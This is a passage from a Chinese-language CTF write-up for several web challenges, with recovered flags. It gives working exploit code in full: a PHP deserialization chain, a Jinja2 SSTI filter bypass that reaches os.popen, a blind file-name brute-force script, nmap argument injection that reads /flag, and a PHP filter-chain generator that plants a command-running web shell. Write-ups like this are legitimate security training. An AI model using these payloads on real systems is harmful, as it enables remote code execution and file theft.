$b->qwe->asd->power = new useless(["seeyou"=>[new her(), "find"]]);

$a = new ArrayIterator($b);
echo urlencode(serialize($a));
```

最后是原生类读文件，当我们想要读取到某个文件时，我们就可以利用SplFileInfo或者SplFileObject类来对文件进行操作。这内置类也只能读取第一行，同样我们可以使用foreach把它们全部都打印出来。

但是这里我们可没有foreach函数可以用，只能读取文件名，所以尝试目录遍历

<https://blog.csdn.net/m0_62422842/article/details/125045832>

我们用FilesystemIterator扫描一下当前目录第一个文件（只能第一个=-=）

```kotlin
fun=/var/www/html/
ctf=FilesystemIterator
```

拿到一个文件名flag_my_baby.php ，打开康康，找到flag

SYC{jUHzFBdyEKq2lySHks}

最终payload：

```mel
?user=C%3A13%3A%22ArrayIterator%22%3A366%3A%7Bx%3Ai%3A0%3BO%3A2%3A%22Me%22%3A3%3A%7Bs%3A3%3A%22qwe%22%3BO%3A3%3A%22her%22%3A3%3A%7Bs%3A12%3A%22%00her%00hername%22%3Bs%3A4%3A%22momo%22%3Bs%3A8%3A%22%00her%00key%22%3Bs%3A1%3A%229%22%3Bs%3A3%3A%22asd%22%3BO%3A9%3A%22important%22%3A1%3A%7Bs%3A5%3A%22power%22%3BO%3A7%3A%22useless%22%3A3%3A%7Bs%3A15%3A%22%00useless%00seeyou%22%3Ba%3A1%3A%7Bs%3A6%3A%22seeyou%22%3Ba%3A2%3A%7Bi%3A0%3BO%3A3%3A%22her%22%3A3%3A%7Bs%3A12%3A%22%00her%00hername%22%3Bs%3A4%3A%22momo%22%3Bs%3A8%3A%22%00her%00key%22%3Bs%3A1%3A%229%22%3Bs%3A3%3A%22asd%22%3BN%3B%7Di%3A1%3Bs%3A4%3A%22find%22%3B%7D%7Ds%3A2%3A%22QW%22%3BN%3Bs%3A3%3A%22YXX%22%3BN%3B%7D%7D%7Ds%3A3%3A%22bro%22%3BN%3Bs%3A6%3A%22secret%22%3BR%3A18%3B%7D%3Bm%3Aa%3A0%3A%7B%7D%7D&file=data://text/plain;base64,bG92ZXlvdQ==&fun=/var/www/html/

POST：ctf=FilesystemIterator
```

## klf_2&klf_3

klf_2的payload复制到klf_3里同样适用=-=

在/robots.txt里找到/secr3ttt

<https://xz.aliyun.com/t/9584>

这道题过滤了很多关键字，经过测试，留下一个列表可以让我们取用需要的字符

```django
{% set orglst = ({ }|select|string|list) %}{}orglst}}
在这里取到下划线和空格
```

可以通过下列语句构造关键字

```bash
{% set pon = dict(po=aa,pen=dd)|join %}    # popen
```

直接上payload

```twig
{% set po = dict(po=aa,p=b)|join %}             #pop
pop被过滤了，构造出pop后用|attr(po)代替 .pop
{% set xhx = (({ }|select|string|list)|attr(po)(24)|string) %}      #_
{% set kong = (({ }|select|string|list)|attr(po)(17)|string) %}     #空格
{% set point = ((g|string|list)|attr(po)(6)|string) %}  //g是全局变量，代表flask这个实例 #.
{% set claz= dict(cla=aa,ss=b)|join %}						#class
{%set clazz=(xhx,xhx,claz,xhx,xhx)|join%}					#__class__
{% set baz = dict(ba=aa,se=b)|join %}						#base
{%set bazz=(xhx,xhx,baz,xhx,xhx)|join%}						#__base__
{% set subz = dict(subc=aa,lasses=b)|join %}				#subclasses
{%set subzz=(xhx,xhx,subz,xhx,xhx)|join%}					#__subclasses__
{% set getz= dict(geti=aa,tem=b)|join %}					#getitem
{%set getzz=(xhx,xhx,getz,xhx,xhx)|join%}					#__getitem__
{% set inz= dict(in=aa,it=b)|join %}						#init
{%set inzz=(xhx,xhx,inz,xhx,xhx)|join%}						#__init__
{% set glo= dict(glo=aa,bals=b)|join %}						#globals
{%set glob=(xhx,xhx,glo,xhx,xhx)|join%}						#__globals__
{% set xi=()|attr(clazz)|attr(bazz)|attr(subzz)()|attr(getzz)(279)|attr(inzz)|attr(glob)|string|attr(getzz)(69) %}       #/        //从另一个表里拿到斜杠
{% set oz= dict(o=aa,s=b)|join %}							#os
{% set pom= dict(po=aa,pen=b)|join %}						#popen
{% set re= dict(re=aa,ad=b)|join %}							#read
{% set ca= dict(c=aa,at=b)|join %}							#cat
{% set f= dict(fl4gf=aa,l4gfl4g=b)|join %}					#fl4gfl4gfl4g
{% set payload=(ca,kong,point,point,xi,point,point,xi,f)|join%}
#cat ../../fl4gfl4gfl4g
{}()|attr(clazz)|attr(bazz)|attr(subzz)()|attr(getzz)(279)|attr(inzz)|attr(glob)|attr(getzz)(oz)|attr(pom)(payload)|attr(re)()}}
#().__class__.__base__.__subclasses__.__getitem__(279).__init__.__globals__.__getitem__(oz).popen(cat ../../fl4gfl4gfl4g).read()
```

__getitem__(279)为[279]

SYC{YARCu1gP5RLkoNNwcI}

## Akane!

这道题要我们猜测flag所在文件的名字，根据不同的回显，相当于盲注。

我们要一步一步猜测文件名，所以要绕过wakeup

```swift
$b = str_replace("Hoshino\":1","Hoshino\":2",$b);
```

调用call方法

```xl
$this->Ruby->func();
```

php这边简单，看代码

```php
<?php
class Hoshino
{
    public $Ruby;

}

class Idol
{
    public $Akane='glob:///var/www/html/The*.php';
    public function __construct($q)
    {
        $this->Akane=$q;
    }

}

$a = new Hoshino();
$a->Ruby= new Idol($argv[1]);
$b = serialize($a);
$b = str_replace("Hoshino\":1","Hoshino\":2",$b);
echo base64_encode($b);
```

这里让Akane的值为$argv[1]的值，可以通过外部终端传入，配合python脚本使用，

python脚本：

```python
import os
import string

import requests

url='https://j8mh5c6z3h7vvi33edzdfdmqa.node.game.sycsec.com/?tuizi='

filename = 'glob:///var/www/html/The'
flag = ''
dic = string.ascii_letters+string.digits+'_-+.'

for j in range(24):
    for i in dic:
        file=filename+flag+i+'*.php'
        print(file)
        read = os.popen('php /home/yinyun/Documents/php文件/test.php '+file).read()
        res = requests.get(url=url+read)
        if 'Kurokawa Akane' in res.text:
            flag+=i
            print(flag)
            break
```

爆出名字为：TheS4crEtF1AgFi1EByo2takuXX.php

SYC{qabhfOQdYBX0MYrA8q}

## scan_tool

<https://blog.csdn.net/weixin_44037296/article/details/110893526>

**考点**：`nmap -oG 写入文件`、`-iL读取扫描文件`、`escapeshellarg`绕过

PHP中的`escapeshellarg()`函数会剔除不可见字符,这个特性可以用来绕过对`-iL`、`-oN`等参数的过滤。

```ini
ip=' -i%faL /flag -o%faN 1.txt '
```

然后看1.txt即可拿到flag

SYC{jvphuvHv43WbXRMoan}

## ezrfi

hint为：

```gcode
w5YubyBvd08gMHcwIG92MCDDlndvIE8ubyAwLjAgMC5vIMOWdjAgMHbDliBPdjAgT3fDliBvLk8gw5Z2TyAwXzAgMF9PIG8uTyAwdjAgw5ZfbyBPd28gw5Z2TyDDli5PIMOWXzAgTy5PIMOWXzAgMHbDliAwLjAgw5Z2w5Ygw5Z3MCBPdsOWIMOWdjAgT1/DliDDlnZPIMOWLk8gw5Z3MCBvd8OWIMOWLm8gTy5vIMOWXzAgMHbDliDDlndvIE93w5YgTy5vIE93TyBvX28gw5YuTyBvLm8gb3dPIMOWXzAgb3dPIMOWXzAgMHZvIG8uTyBPd8OWIE92byAwLsOWIMOWdjAgTy7DliAwLjAgMHfDliBvLsOWIG93byBvdzAgMHZvIMOWLm8gb3dPIG9fMCDDli5PIG9fbyBPd8OWIE8ubyBvdzAgw5ZfbyBvd28gw5YuMCDDlnZPIG9fTyBPLsOWIE92MCBPdzAgby7DliAwdjAgT3YwIE9fTyBvLk8gT3bDliDDlnYwIMOWXzAgw5Z3byBvd08gT19vIE93w5Ygby5PIMOWdk8gby4wIDBfMCDDll9vIG93TyBPXzAgMC7DliDDli5vIE8uTyBPdzAgT19vIMOWdjAgb3cwIMOWdjAgT18wIMOWdm8gw5Z2w5Ygw5ZfbyAwX8OWIMOWdm8gw5Z2w5YgMHcwIE92w5Ygw5YubyDDli4wIMOWLm8gb3ZvIMOWLjAgw5YuMCAwd28gb3dPIG8uTyAwd8OWIDB2MCBvd8OWIMOWdzAgw5YubyAwdzAgT1/DliBvX08gw5Z2byAg
```

base64解码：

```stylus
Ö.o owO 0w0 ov0 Öwo O.o 0.0 0.o Öv0 0vÖ Ov0 OwÖ o.O ÖvO 0_0 0_O o.O 0v0 Ö_o Owo ÖvO Ö.O Ö_0 O.O Ö_0 0vÖ 0.0 ÖvÖ Öw0 OvÖ Öv0 O_Ö ÖvO Ö.O Öw0 owÖ Ö.o O.o Ö_0 0vÖ Öwo OwÖ O.o OwO o_o Ö.O o.o owO Ö_0 owO Ö_0 0vo o.O OwÖ Ovo 0.Ö Öv0 O.Ö 0.0 0wÖ o.Ö owo ow0 0vo Ö.o owO o_0 Ö.O o_o OwÖ O.o ow0 Ö_o owo Ö.0 ÖvO o_O O.Ö Ov0 Ow0 o.Ö 0v0 Ov0 O_O o.O OvÖ Öv0 Ö_0 Öwo owO O_o OwÖ o.O ÖvO o.0 0_0 Ö_o owO O_0 0.Ö Ö.o O.O Ow0 O_o Öv0 ow0 Öv0 O_0 Övo ÖvÖ Ö_o 0_Ö Övo ÖvÖ 0w0 OvÖ Ö.o Ö.0 Ö.o ovo Ö.0 Ö.0 0wo owO o.O 0wÖ 0v0 owÖ Öw0 Ö.o 0w0 O_Ö o_O Övo
```

尊嘟假嘟解密：

```gcode
Shy0JhFpsi+njV0IfFfzS44KIcwPFg312qo6gfdk0+DzcoMdSgVs15cERxpqnPJh4Y3b3i/mcbkPlHGTIA6/A8CQU8UX6j9w5HKy
```

rc4解密：密钥靠猜：Syclover

```ruby
文件包含逻辑是include($file.".py"),你能找到flag文件位置吗??
```

后缀给死了，我们可以利用`php filter chain`突破后缀”限制”。

```python
import requests

url = "https://o8psad59go93x7xvicykjqu7c.node.game.sycsec.com/index.php"
#可以读取到的文件
file_to_use = "/var/hint"
#要执行的命令
command = "cat /ffffffllllag"

#两个分号避开了最终 base64 编码中的斜杠
#<?=`$_GET[0]`;;?>
base64_payload = "PD89YCRfR0VUWzBdYDs7Pz4"

conversions = {
    'R': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UTF16.EUCTW|convert.iconv.MAC.UCS2',
    'B': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UTF16.EUCTW|convert.iconv.CP1256.UCS2',
    'C': 'convert.iconv.UTF8.CSISO2022KR',
    '8': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.L6.UCS2',
    '9': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.ISO6937.JOHAB',
    'f': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.L7.SHIFTJISX0213',
    's': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.L3.T.61',
    'z': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.L7.NAPLPS',
    'U': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.CP1133.IBM932',
    'P': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.UCS-2LE.UCS-2BE|convert.iconv.TCVN.UCS2|convert.iconv.857.SHIFTJISX0213',
    'V': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.UCS-2LE.UCS-2BE|convert.iconv.TCVN.UCS2|convert.iconv.851.BIG5',
    '0': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.UCS-2LE.UCS-2BE|convert.iconv.TCVN.UCS2|convert.iconv.1046.UCS2',
    'Y': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.UTF8|convert.iconv.ISO-IR-111.UCS2',
    'W': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.UTF8|convert.iconv.851.UTF8|convert.iconv.L7.UCS2',
    'd': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.UTF8|convert.iconv.ISO-IR-111.UJIS|convert.iconv.852.UCS2',
    'D': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.UTF8|convert.iconv.SJIS.GBK|convert.iconv.L10.UCS2',
    '7': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.EUCTW|convert.iconv.L4.UTF8|convert.iconv.866.UCS2',
    '4': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.EUCTW|convert.iconv.L4.UTF8|convert.iconv.IEC_P271.UCS2'
}

# generate some garbage base64
filters = "convert.iconv.UTF8.CSISO2022KR|"
filters += "convert.base64-encode|"
# make sure to get rid of any equal signs in both the string we just generated and the rest of the file
filters += "convert.iconv.UTF8.UTF7|"

for c in base64_payload[::-1]:
        filters += conversions[c] + "|"
        # decode and reencode to get rid of everything that isn't valid base64
        filters += "convert.base64-decode|"
        filters += "convert.base64-encode|"
        # get rid of equal signs
        filters += "convert.iconv.UTF8.UTF7|"

filters += "convert.base64-decode"

final_payload = f"php://filter/{filters}/resource={file_to_use}"

r = requests.get(url, params={
    "0": command,
    "action": "xxx",
    "file": final_payload
})

print(r.text)
```

SYC{The PhpFFffilter 0n File-include vulnerabilities is s0 Amazing!!#@##}
